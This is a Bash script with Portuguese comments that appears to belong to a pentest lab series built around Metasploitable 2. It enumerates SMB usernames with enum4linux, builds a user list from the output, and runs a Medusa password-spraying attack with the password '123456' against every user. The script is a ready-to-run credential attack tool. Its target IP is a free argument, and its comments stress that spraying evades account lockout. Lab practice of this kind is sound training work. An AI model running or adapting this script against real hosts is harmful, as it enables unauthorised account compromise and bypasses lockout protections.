#!/bin/bash
# ============================================================
# 03_smb_password_spraying.sh
# Enumeracao de usuarios SMB + password spraying no
# Metasploitable 2 (Samba).
#
# Password spraying = testar UMA senha comum contra VARIOS
# usuarios, em vez de varias senhas contra um unico usuario.
# Isso reduz o risco de bloqueio de conta por excesso de
# tentativas e e uma tecnica muito usada em ataques reais.
#
# PRE-REQUISITOS:
#   - Kali Linux com enum4linux (ou smbclient) e Medusa
#   - Metasploitable 2 com Samba ativo (porta 139/445)
#
# USO:
#   chmod +x 03_smb_password_spraying.sh
#   ./03_smb_password_spraying.sh <IP_DO_ALVO>
# ============================================================

set -euo pipefail

ALVO="${1:-}"
WORDLIST_USUARIOS="../wordlists/usuarios.txt"
USUARIOS_ENUMERADOS="usuarios_smb_enumerados.txt"

if [ -z "$ALVO" ]; then
  echo "Uso: $0 <IP_DO_ALVO>"
  echo "Exemplo: $0 192.168.56.102"
  exit 1
fi

echo "[1/3] Enumerando usuarios SMB em $ALVO com enum4linux ..."
enum4linux -U "$ALVO" | tee enum4linux_output.txt

echo ""
echo "[2/3] Extraindo nomes de usuario encontrados para uma wordlist ..."
grep -oP '(?<=user:\[)[^\]]+' enum4linux_output.txt > "$USUARIOS_ENUMERADOS" || true

if [ ! -s "$USUARIOS_ENUMERADOS" ]; then
  echo "Nenhum usuario extraido automaticamente; usando wordlist padrao."
  USUARIOS_ENUMERADOS="$WORDLIST_USUARIOS"
fi

echo "Usuarios que serao testados:"
cat "$USUARIOS_ENUMERADOS"
echo ""

echo "[3/3] Password spraying: testando UMA senha comum contra todos os usuarios ..."
SENHA_COMUM="123456"

medusa -h "$ALVO" \
       -U "$USUARIOS_ENUMERADOS" \
       -p "$SENHA_COMUM" \
       -M smbnt \
       -t 4

echo ""
echo "Ataque de password spraying finalizado."
